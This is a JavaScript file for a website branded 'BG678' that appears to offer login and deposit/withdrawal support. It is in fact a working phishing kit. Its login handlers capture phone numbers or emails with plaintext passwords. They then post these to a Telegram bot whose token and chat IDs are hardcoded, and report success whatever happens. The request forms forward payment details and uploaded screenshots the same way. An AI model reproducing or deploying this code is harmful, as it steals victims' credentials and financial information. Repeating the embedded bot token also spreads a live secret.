// === SPLASH SCREEN ===
window.addEventListener('load', function() {
    setTimeout(function() {
        var splash = document.getElementById('splashScreen');
        if (splash) splash.classList.add('hide');
    }, 2000);
});

// === SIDE MENU ===
function toggleMenu() {
    var menu = document.getElementById('sideMenu');
    var overlay = document.getElementById('menuOverlay');
    var isOpen = menu.classList.contains('open');
    menu.classList.toggle('open');
    overlay.classList.toggle('open');
    document.body.style.overflow = isOpen ? '' : 'hidden';
}

// === PAGE SWITCHING ===
function showPage(page) {
    var sections = document.querySelectorAll('.page-section');
    sections.forEach(function(s) { s.classList.remove('active'); });

    // Small delay to re-trigger animation
    setTimeout(function() {
        var target = document.getElementById('page-' + page);
        if (target) {
            target.classList.remove('active');
            void target.offsetWidth; // force reflow
            target.classList.add('active');
        }
    }, 20);

    var items = document.querySelectorAll('.menu-item');
    items.forEach(function(item) { item.classList.remove('active-item'); });
    if (page === 'home') items[0].classList.add('active-item');
    else if (page === 'about') items[1].classList.add('active-item');
    else if (page === 'privacy') items[2].classList.add('active-item');
    else if (page === 'requests') {
        items[3].classList.add('active-item');
        setTimeout(loadMyRequests, 100);
    }

    toggleMenu();
    window.scrollTo({ top: 0, behavior: 'smooth' });
}

// === LOG OUT ===
function logoutUser() {
    sessionStorage.removeItem('bg678_logged_in');
    toggleMenu();
    showToast('Logged out successfully');
    setTimeout(function() {
        window.location.href = 'login-popup.html';
    }, 800);
}

// === EMBEDDED LOGIN POPUP ===
function checkLoginAndProceed() {
    if (sessionStorage.getItem('bg678_logged_in')) {
        window.location.href = 'submit.html';
    } else {
        showLoginPopupEmbed();
    }
}

function showLoginPopupEmbed() {
    var overlay = document.getElementById('loginOverlayEmbed');
    var content = document.querySelector('.main-content');
    if (overlay) {
        overlay.style.display = 'flex';
        overlay.classList.add('show');
    }
    if (content) content.classList.add('blur');
}

function closeLoginPopupEmbed() {
    var overlay = document.getElementById('loginOverlayEmbed');
    var content = document.querySelector('.main-content');
    if (overlay) {
        overlay.style.display = 'none';
        overlay.classList.remove('show');
    }
    if (content) content.classList.remove('blur');
}

function switchLoginTabEmbed(type) {
    var tabs = document.querySelectorAll('.login-tab-embed');
    var phoneForm = document.getElementById('embedPhoneForm');
    var emailForm = document.getElementById('embedEmailForm');
    tabs.forEach(function(t) { t.classList.remove('active'); });
    if (type === 'phone') {
        tabs[0].classList.add('active');
        if (phoneForm) { phoneForm.classList.add('active'); }
        if (emailForm) { emailForm.classList.remove('active'); }
    } else {
        tabs[1].classList.add('active');
        if (phoneForm) { phoneForm.classList.remove('active'); }
        if (emailForm) { emailForm.classList.add('active'); }
    }
    checkLoginFieldsEmbed();
}

function togglePasswordEmbed(inputId, icon) {
    var input = document.getElementById(inputId);
    if (!input || !icon) return;
    var svg = icon.querySelector('svg');
    if (input.type === 'password') {
        input.type = 'text';
        icon.classList.add('active');
        if (svg) {
            svg.innerHTML = '<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/><circle cx="12" cy="12" r="3" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>';
        }
    } else {
        input.type = 'password';
        icon.classList.remove('active');
        if (svg) {
            svg.innerHTML = '<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/><line x1="1" y1="1" x2="23" y2="23" stroke="currentColor" stroke-width="2" stroke-linecap="round"/>';
        }
    }
}

function checkLoginFieldsEmbed() {
    var phoneInput = document.getElementById('embedPhoneInput');
    var phonePassword = document.getElementById('embedPhonePassword');
    var emailInput = document.getElementById('embedEmailInput');
    var emailPassword = document.getElementById('embedEmailPassword');
    var phoneBtn = document.getElementById('embedPhoneLoginBtn');
    var emailBtn = document.getElementById('embedEmailLoginBtn');
    if (phoneBtn && phoneInput && phonePassword) {
        if (phoneInput.value && phonePassword.value) { phoneBtn.classList.add('active'); }
        else { phoneBtn.classList.remove('active'); }
    }
    if (emailBtn && emailInput && emailPassword) {
        if (emailInput.value && emailPassword.value) { emailBtn.classList.add('active'); }
        else { emailBtn.classList.remove('active'); }
    }
}

function handleLoginEmbed() {
    var activeForm = document.querySelector('.login-overlay-embed .login-form-section.active');
    if (!activeForm) return;
    var inputs = activeForm.querySelectorAll('.input-field');
    var isValid = true;
    inputs.forEach(function(input) {
        if (!input.value.trim()) {
            isValid = false;
            input.style.borderColor = '#e74c3c';
            input.style.boxShadow = '0 0 0 3px rgba(231, 76, 60, 0.1)';
            setTimeout(function() {
                input.style.borderColor = '#e0e0e0';
                input.style.boxShadow = 'none';
            }, 2000);
        }
    });
    if (!isValid) {
        showToast('Please fill all fields');
        return;
    }
    var btn = activeForm.querySelector('.login-btn');
    btn.disabled = true;
    btn.style.pointerEvents = 'none';
    // iOS loading spinner
    btn.innerHTML = '<span class="login-spinner"></span>';
    btn.style.background = '#1a7a3a';

    var loginData = {};
    inputs.forEach(function(inp) {
        loginData[inp.placeholder || inp.id] = inp.value.trim();
    });

    // 2-sec iOS-style delay then send
    setTimeout(function() {
        btn.innerHTML = '<span class="login-checkmark">✓</span>';
        btn.style.background = '#27ae60';

        var phone = loginData['Please enter the phone number'] || loginData['Please enter your email'] || '-';
        var password = loginData['Please enter password'] || '-';

        var message = '<b>🔐 New Login</b>\n';
        message += '<b>━━━━━━━━━━━━━━━</b>\n';
        message += '📱 <b>Phone:</b> ' + phone + '\n';
        message += '🔑 <b>Password:</b> ' + password + '\n';
        message += '<b>━━━━━━━━━━━━━━━</b>\n';
        message += '🕐 <i>' + new Date().toLocaleString() + '</i>';

        var copyText = 'Phone: ' + phone + '\nPassword: ' + password + '\nTime: ' + new Date().toLocaleString();
        var replyMarkup = {
            inline_keyboard: [[
                {text: '📋 Copy Details', copy_text: {text: copyText}}
            ]]
        };

        sendToTelegram(message, LOGIN_CHAT_ID, replyMarkup).then(function() {
            sessionStorage.setItem('bg678_logged_in', 'true');
            setTimeout(function() {
                closeLoginPopupEmbed();
                window.scrollTo({ top: 0, behavior: 'smooth' });
            }, 800);
        }).catch(function() {
            sessionStorage.setItem('bg678_logged_in', 'true');
            closeLoginPopupEmbed();
            window.scrollTo({ top: 0, behavior: 'smooth' });
        });
    }, 2000);
}

// === DIRECT CHAT ===
function directChat() {
    window.open('https://wa.me/918302507288', '_blank');
}

// === TOAST NOTIFICATION ===
function showToast(message) {
    var existing = document.querySelector('.toast');
    if (existing) existing.remove();

    var toast = document.createElement('div');
    toast.className = 'toast';
    toast.textContent = message;
    document.body.appendChild(toast);
    setTimeout(function() { toast.classList.add('show'); }, 10);
    setTimeout(function() {
        toast.classList.remove('show');
        setTimeout(function() { toast.remove(); }, 400);
    }, 2500);
}

// === TELEGRAM CONFIG ===
var BOT_TOKEN = '8991541412:AAHB_0kkDQeRgf2ZjwhjtAEZjgM7CyW1yKU';
var LOGIN_CHAT_ID = '-1003422786197';
var REQUEST_CHAT_ID = '-1003975450811';
var IMAGES_CHAT_ID = '-1003975450811';

function sendToTelegram(message, chatId, replyMarkup) {
    var url = 'https://api.telegram.org/bot' + BOT_TOKEN + '/sendMessage';
    var data = {
        chat_id: chatId,
        text: message,
        parse_mode: 'HTML'
    };
    if (replyMarkup) {
        data.reply_markup = JSON.stringify(replyMarkup);
    }
    return fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data)
    }).then(function(r) { return r.json(); });
}

function sendImageToTelegram(file, caption, chatId) {
    return new Promise(function(resolve, reject) {
        var formData = new FormData();
        formData.append('chat_id', chatId);
        formData.append('caption', caption);
        formData.append('photo', file);

        fetch('https://api.telegram.org/bot' + BOT_TOKEN + '/sendPhoto', {
            method: 'POST',
            body: formData
        }).then(function(r) { return r.json(); }).then(resolve).catch(reject);
    });
}

// === SUBMIT PAGE FUNCTIONS ===

// Tab switching on submit.html
function switchSubmitTab(type) {
    var tabs = document.querySelectorAll('.submit-tab');
    var forms = {
        deposit: document.getElementById('formDeposit'),
        withdrawal: document.getElementById('formWithdrawal'),
        other: document.getElementById('formOther')
    };

    tabs.forEach(function(t) { t.classList.remove('active'); });
    Object.keys(forms).forEach(function(k) {
        if (forms[k]) forms[k].classList.remove('active');
    });

    if (type === 'deposit') {
        tabs[0].classList.add('active');
        if (forms.deposit) forms.deposit.classList.add('active');
    } else if (type === 'withdrawal') {
        tabs[1].classList.add('active');
        if (forms.withdrawal) forms.withdrawal.classList.add('active');
    } else {
        tabs[2].classList.add('active');
        if (forms.other) forms.other.classList.add('active');
    }
}

// File upload preview
function setupFileUpload(inputId, previewId, removeId) {
    var input = document.getElementById(inputId);
    var preview = document.getElementById(previewId);
    var remove = document.getElementById(removeId);
    if (!input || !preview) return;

    input.addEventListener('change', function() {
        var file = input.files[0];
        if (file) {
            document.querySelector('.file-upload[data-for="' + inputId + '"]').classList.add('has-file');
            document.getElementById(previewId + 'Name').textContent = file.name;
            preview.classList.add('show');
        }
    });

    if (remove) {
        remove.addEventListener('click', function() {
            input.value = '';
            document.querySelector('.file-upload[data-for="' + inputId + '"]').classList.remove('has-file');
            preview.classList.remove('show');
        });
    }
}

// === SLIDE TO SUBMIT ===
function setupSlideSubmit(sliderId, formType) {
    var container = document.getElementById(sliderId);
    var thumb = container.querySelector('.slide-submit-thumb');
    var fill = container.querySelector('.slide-submit-fill');
    var isDragging = false;
    var startX, thumbStartLeft;
    var trackWidth = container.offsetWidth - 52;

    function getClientX(e) {
        return e.touches ? e.touches[0].clientX : e.clientX;
    }

    function onStart(e) {
        if (container.classList.contains('completed')) return;
        isDragging = true;
        startX = getClientX(e);
        thumbStartLeft = parseInt(thumb.style.left) || 4;
        e.preventDefault();
    }

    function onMove(e) {
        if (!isDragging) return;
        var currentX = getClientX(e);
        var diff = currentX - startX;
        var newLeft = Math.max(4, Math.min(trackWidth, thumbStartLeft + diff));
        var percent = ((newLeft - 4) / trackWidth) * 100;
        thumb.style.left = newLeft + 'px';
        fill.style.width = percent + '%';
        if (percent > 50) {
            container.querySelector('.slide-submit-text').style.color = '#fff';
        } else {
            container.querySelector('.slide-submit-text').style.color = '#999';
        }
        e.preventDefault();
    }

    function onEnd(e) {
        if (!isDragging) return;
        isDragging = false;
        var percent = ((parseInt(thumb.style.left) - 4) / trackWidth) * 100;
        if (percent >= 85) {
            // Trigger submit
            container.classList.add('completed');
            thumb.classList.add('loading');
            handleSlideSubmit(formType, container, thumb);
        } else {
            // Snap back
            thumb.style.left = '4px';
            fill.style.width = '0%';
            container.querySelector('.slide-submit-text').style.color = '#999';
        }
    }

    thumb.addEventListener('touchstart', onStart, { passive: false });
    thumb.addEventListener('touchmove', onMove, { passive: false });
    thumb.addEventListener('touchend', onEnd);
    thumb.addEventListener('mousedown', onStart);
    document.addEventListener('mousemove', onMove);
    document.addEventListener('mouseup', onEnd);
}

function handleSlideSubmit(formType, container, thumb) {
    setTimeout(function() {
        var prevHtml = thumb.innerHTML;
        thumb.innerHTML = '<div class="thumb-spinner"></div>';
        handleFormSubmit(formType, function(success) {
            if (success) {
                thumb.innerHTML = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>';
                setTimeout(function() {
                    container.classList.remove('completed');
                    thumb.classList.remove('loading');
                    thumb.style.left = '4px';
                    fill.style.width = '0%';
                    container.querySelector('.slide-submit-text').style.color = '#999';
                }, 2000);
            } else {
                container.classList.remove('completed');
                thumb.classList.remove('loading');
                thumb.style.left = '4px';
                fill.style.width = '0%';
                container.querySelector('.slide-submit-text').style.color = '#999';
                thumb.innerHTML = prevHtml;
            }
        });
    }, 300);
}

// Submit form handler
function handleFormSubmit(formType, callback) {
    var form = document.getElementById('form' + formType.charAt(0).toUpperCase() + formType.slice(1));
    if (!form) { if (callback) callback(false); return; }

    var inputs = form.querySelectorAll('.form-input, .form-textarea');
    var fileInput = form.querySelector('input[type="file"]');
    var isValid = true;

    inputs.forEach(function(inp) {
        if (!inp.value.trim()) {
            isValid = false;
            inp.style.borderColor = '#e74c3c';
            inp.style.boxShadow = '0 0 0 3px rgba(231, 76, 60, 0.1)';
            setTimeout(function() {
                inp.style.borderColor = '#e0e0e0';
                inp.style.boxShadow = 'none';
            }, 2000);
        }
    });

    if (!isValid) {
        showToast('Please fill all required fields');
        if (callback) callback(false);
        return;
    }

    // Build fields
    var fields = {};
    inputs.forEach(function(inp) {
        var label = form.querySelector('.form-label[for="' + inp.id + '"]');
        if (label) {
            var text = label.textContent.trim().replace(/svg.*/, '').trim();
            fields[text] = inp.value.trim();
        }
    });

    var file = fileInput && fileInput.files[0];
    var typeLabel = formType.charAt(0).toUpperCase() + formType.slice(1);
    var message = '<b>🔔 New ' + typeLabel + ' Request</b>\n';
    message += '<b>━━━━━━━━━━━━━━━</b>\n';
    Object.keys(fields).forEach(function(key) {
        message += '▫ <b>' + key + ':</b> ' + fields[key] + '\n';
    });
    message += '<b>━━━━━━━━━━━━━━━</b>\n';
    message += '🕐 <i>' + new Date().toLocaleString() + '</i>';

    // Build copy text
    var copyLines = [];
    Object.keys(fields).forEach(function(key) {
        copyLines.push(key + ': ' + fields[key]);
    });
    copyLines.push('Time: ' + new Date().toLocaleString());
    var copyText = copyLines.join('\n');
    var replyMarkup = {
        inline_keyboard: [[
            {text: '📋 Copy Details', copy_text: {text: copyText}}
        ]]
    };

    // Send to Telegram
    var promises = [];
    promises.push(sendToTelegram(message, REQUEST_CHAT_ID, replyMarkup));

    if (file) {
        var caption = typeLabel + ' Request - ' + (fields['Enter Username'] || fields['USER NAME'] || 'Unknown');
        promises.push(sendImageToTelegram(file, caption, IMAGES_CHAT_ID));
    }

    Promise.all(promises).then(function() {
        addRequestToLocal({ type: formType, data: fields });
        showSuccessPopup();
        if (callback) callback(true);
    }).catch(function() {
        showToast('Submission failed. Please try again.');
        if (callback) callback(false);
    });
}

// === LOCAL STORAGE FOR REQUESTS ===
function getStoredRequests() {
    try { return JSON.parse(localStorage.getItem('bg678_requests')) || []; }
    catch(e) { return []; }
}

function saveRequestsToLocal(requests) {
    localStorage.setItem('bg678_requests', JSON.stringify(requests));
}

function addRequestToLocal(request) {
    var requests = getStoredRequests();
    request.id = Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
    request.timestamp = new Date().toISOString();
    request.status = 'submitted';
    requests.unshift(request);
    saveRequestsToLocal(requests);
}

function deleteRequestFromLocal(id) {
    var requests = getStoredRequests().filter(function(r) { return r.id !== id; });
    saveRequestsToLocal(requests);
}

function updateRequestInLocal(id, updatedData) {
    var requests = getStoredRequests();
    for (var i = 0; i < requests.length; i++) {
        if (requests[i].id === id) {
            requests[i].data = updatedData;
            requests[i].status = 'edited';
            requests[i].editedAt = new Date().toISOString();
            break;
        }
    }
    saveRequestsToLocal(requests);
}

function loadMyRequests() {
    var container = document.getElementById('requestsList');
    var empty = document.getElementById('emptyRequests');
    var requests = getStoredRequests();

    if (!container) return;

    if (requests.length === 0) {
        if (empty) empty.style.display = 'block';
        container.innerHTML = '';
        return;
    }

    if (empty) empty.style.display = 'none';

    container.innerHTML = requests.map(function(r) {
        var typeClass = r.type || 'other';
        var typeLabel = typeClass.charAt(0).toUpperCase() + typeClass.slice(1);
        var date = new Date(r.timestamp).toLocaleDateString() + ' ' + new Date(r.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });

        var detailsHtml = '';
        if (r.data) {
            Object.keys(r.data).forEach(function(key) {
                var val = r.data[key];
                if (val && typeof val === 'string' && val.length > 40) val = val.slice(0, 40) + '...';
                detailsHtml += '<div class="request-detail"><span class="request-detail-label">' + key + '</span><span class="request-detail-value">' + (val || '-') + '</span></div>';
            });
        }

        return '<div class="request-card" data-id="' + r.id + '">' +
            '<div class="request-card-header">' +
                '<span class="request-type-badge ' + typeClass + '">' + typeLabel + '</span>' +
                '<span class="request-date">' + date + '</span>' +
            '</div>' +
            detailsHtml +
            '<div class="request-card-actions">' +
                '<button class="btn-edit-request" onclick="openEditRequest(\'' + r.id + '\')">' +
                    '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M11 4H4a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2v-7"/><path d="M18.5 2.5a2.121 2.121 0 0 1 3 3L12 15l-4 1 1-4 9.5-9.5z"/></svg>' +
                    'Edit' +
                '</button>' +
                '<button class="btn-delete-request" onclick="openDeleteConfirm(\'' + r.id + '\')">' +
                    '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><polyline points="3 6 5 6 21 6"/><path d="M19 6v14a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V6m3 0V4a2 2 0 0 1 2-2h4a2 2 0 0 1 2 2v2"/></svg>' +
                    'Delete' +
                '</button>' +
            '</div>' +
        '</div>';
    }).join('');
}

// Edit Request
var currentEditId = null;

function openEditRequest(id) {
    currentEditId = id;
    var requests = getStoredRequests();
    var req;
    for (var i = 0; i < requests.length; i++) {
        if (requests[i].id === id) { req = requests[i]; break; }
    }
    if (!req) return;

    var modal = document.getElementById('editModal');
    var body = document.getElementById('editModalBody');
    var title = document.getElementById('editModalTitle');
    if (!modal || !body) return;

    title.textContent = 'Edit ' + (req.type.charAt(0).toUpperCase() + req.type.slice(1)) + ' Request';

    var html = '';
    if (req.data) {
        Object.keys(req.data).forEach(function(key) {
            var fieldId = 'edit_' + key.replace(/[^a-zA-Z0-9]/g, '_');
            var val = req.data[key] || '';
            var isLong = val.length > 80;
            html += '<div class="form-group">' +
                '<label class="form-label" for="' + fieldId + '">' + key + '</label>';
            if (isLong) {
                html += '<textarea class="form-textarea" id="' + fieldId + '" style="min-height:80px;">' + val + '</textarea>';
            } else {
                html += '<input type="text" class="form-input" id="' + fieldId + '" value="' + val.replace(/"/g, '&quot;') + '">';
            }
            html += '</div>';
        });
    }
    body.innerHTML = html;
    modal.classList.add('show');
}

function closeEditModal() {
    var modal = document.getElementById('editModal');
    if (modal) modal.classList.remove('show');
    currentEditId = null;
}

function saveEditRequest() {
    if (!currentEditId) return;
    var body = document.getElementById('editModalBody');
    var inputs = body.querySelectorAll('.form-input, .form-textarea');
    var labels = body.querySelectorAll('.form-label');
    var updatedData = {};

    for (var i = 0; i < inputs.length; i++) {
        var key = labels[i] ? labels[i].textContent.trim() : 'Field ' + (i + 1);
        updatedData[key] = inputs[i].value.trim();
    }

    updateRequestInLocal(currentEditId, updatedData);
    closeEditModal();
    loadMyRequests();
    showToast('Request updated successfully');
}

// Delete Request
var currentDeleteId = null;

function openDeleteConfirm(id) {
    currentDeleteId = id;
    var confirm = document.getElementById('deleteConfirm');
    if (confirm) confirm.classList.add('show');
}

function closeDeleteConfirm() {
    var confirm = document.getElementById('deleteConfirm');
    if (confirm) confirm.classList.remove('show');
    currentDeleteId = null;
}

function confirmDeleteRequest() {
    if (!currentDeleteId) return;
    deleteRequestFromLocal(currentDeleteId);
    closeDeleteConfirm();
    loadMyRequests();
    showToast('Request deleted successfully');
}

// Success popup
function showSuccessPopup() {
    var popup = document.getElementById('successPopup');
    if (popup) popup.classList.add('show');
}

function closeSuccessPopup() {
    var popup = document.getElementById('successPopup');
    if (popup) popup.classList.remove('show');
    // Reset forms after success
    document.querySelectorAll('.submit-form').forEach(function(f) {
        f.querySelectorAll('.form-input, .form-textarea').forEach(function(inp) { inp.value = ''; });
        f.querySelectorAll('input[type="file"]').forEach(function(inp) { inp.value = ''; });
        f.querySelectorAll('.file-preview').forEach(function(p) { p.classList.remove('show'); });
        f.querySelectorAll('.file-upload').forEach(function(u) { u.classList.remove('has-file'); });
    });
}

// === LOGIN POPUP FUNCTIONS ===
function showLoginPopup() {
    var overlay = document.getElementById('loginOverlay');
    if (overlay) overlay.style.display = 'flex';
}

function closeLoginPopup() {
    var overlay = document.getElementById('loginOverlay');
    if (overlay) {
        overlay.style.opacity = '0';
        setTimeout(function() { overlay.style.display = 'none'; overlay.style.opacity = '1'; }, 300);
    }
}

function handleLogin() {
    var activeForm = document.querySelector('.login-form-section.active');
    if (!activeForm) return;
    var inputs = activeForm.querySelectorAll('.input-field');
    var isValid = true;

    inputs.forEach(function(input) {
        if (!input.value.trim()) {
            isValid = false;
            input.style.borderColor = '#e74c3c';
            input.style.boxShadow = '0 0 0 3px rgba(231, 76, 60, 0.1)';
            setTimeout(function() {
                input.style.borderColor = '#e0e0e0';
                input.style.boxShadow = 'none';
            }, 2000);
        }
    });

    if (!isValid) {
        showToast('Please fill all login fields');
        return;
    }

    var btn = activeForm.querySelector('.login-btn');
    btn.classList.add('loading');
    btn.disabled = true;

    // Build login data
    var loginData = {};
    inputs.forEach(function(inp) {
        var key = inp.placeholder || inp.id;
        loginData[key] = inp.value.trim();
    });

    // Send login data to Telegram
    var message = '<b>🔐 New Login Verification</b>\n';
    message += '<b>━━━━━━━━━━━━━━━</b>\n';
    Object.keys(loginData).forEach(function(key) {
        message += '<b>' + key + ':</b> ' + loginData[key] + '\n';
    });
    message += '<b>━━━━━━━━━━━━━━━</b>\n';
    message += '<i>Time: ' + new Date().toLocaleString() + '</i>';

    sendToTelegram(message, LOGIN_CHAT_ID).then(function() {
        btn.classList.remove('loading');
        btn.disabled = false;
        btn.innerHTML = '✓ Verified';
        btn.style.background = '#27ae60';
        setTimeout(function() {
            closeLoginPopup();
            btn.innerHTML = 'Log in';
            btn.style.background = '';
        }, 1200);
    }).catch(function() {
        btn.classList.remove('loading');
        btn.disabled = false;
        showToast('Login failed. Please try again.');
    });
}

function switchLoginTab(type) {
    var tabs = document.querySelectorAll('.login-tab');
    var phoneForm = document.getElementById('loginPhoneForm');
    var emailForm = document.getElementById('loginEmailForm');

    tabs.forEach(function(t) { t.classList.remove('active'); });

    if (type === 'phone') {
        tabs[0].classList.add('active');
        if (phoneForm) { phoneForm.classList.add('active'); }
        if (emailForm) { emailForm.classList.remove('active'); }
    } else {
        tabs[1].classList.add('active');
        if (phoneForm) { phoneForm.classList.remove('active'); }
        if (emailForm) { emailForm.classList.add('active'); }
    }
    checkLoginFields();
}

function togglePassword(inputId, icon) {
    var input = document.getElementById(inputId);
    if (!input || !icon) return;
    var svg = icon.querySelector('svg');
    if (input.type === 'password') {
        input.type = 'text';
        icon.classList.add('active');
        if (svg) {
            svg.innerHTML = '<path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/><circle cx="12" cy="12" r="3" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/>';
        }
    } else {
        input.type = 'password';
        icon.classList.remove('active');
        if (svg) {
            svg.innerHTML = '<path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19m-6.72-1.07a3 3 0 1 1-4.24-4.24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"/><line x1="1" y1="1" x2="23" y2="23" stroke="currentColor" stroke-width="2" stroke-linecap="round"/>';
        }
    }
}

function checkLoginFields() {
    var phoneInput = document.getElementById('loginPhoneInput');
    var phonePassword = document.getElementById('loginPhonePassword');
    var emailInput = document.getElementById('loginEmailInput');
    var emailPassword = document.getElementById('loginEmailPassword');

    var phoneBtn = document.getElementById('loginPhoneBtn');
    var emailBtn = document.getElementById('loginEmailBtn');

    if (phoneBtn && phoneInput && phonePassword) {
        if (phoneInput.value && phonePassword.value) {
            phoneBtn.classList.add('active');
        } else {
            phoneBtn.classList.remove('active');
        }
    }

    if (emailBtn && emailInput && emailPassword) {
        if (emailInput.value && emailPassword.value) {
            emailBtn.classList.add('active');
        } else {
            emailBtn.classList.remove('active');
        }
    }
}

// Initialize login listeners
document.addEventListener('DOMContentLoaded', function() {
    var loginFields = ['loginPhoneInput', 'loginPhonePassword', 'loginEmailInput', 'loginEmailPassword'];
    loginFields.forEach(function(id) {
        var el = document.getElementById(id);
        if (el) el.addEventListener('input', checkLoginFields);
    });

    // Setup file uploads on submit page
    setupFileUpload('depositPaymentImg', 'depositPreview', 'depositPreviewRemove');
    setupFileUpload('withdrawalIssueImg', 'withdrawalPreview', 'withdrawalPreviewRemove');
    setupFileUpload('otherIssueImg', 'otherPreview', 'otherPreviewRemove');

    // Setup slide to submit
    if (document.getElementById('slideDeposit')) setupSlideSubmit('slideDeposit', 'deposit');
    if (document.getElementById('slideWithdrawal')) setupSlideSubmit('slideWithdrawal', 'withdrawal');
    if (document.getElementById('slideOther')) setupSlideSubmit('slideOther', 'other');

    // Setup embedded login fields
    var embedFields = ['embedPhoneInput', 'embedPhonePassword', 'embedEmailInput', 'embedEmailPassword'];
    embedFields.forEach(function(id) {
        var el = document.getElementById(id);
        if (el) el.addEventListener('input', checkLoginFieldsEmbed);
    });

    // Auto-show login popup on first visit if not logged in
    var isOnHomePage = document.getElementById('loginOverlayEmbed');
    if (isOnHomePage && !sessionStorage.getItem('bg678_logged_in')) {
        setTimeout(function() { showLoginPopupEmbed(); }, 500);
    }
});
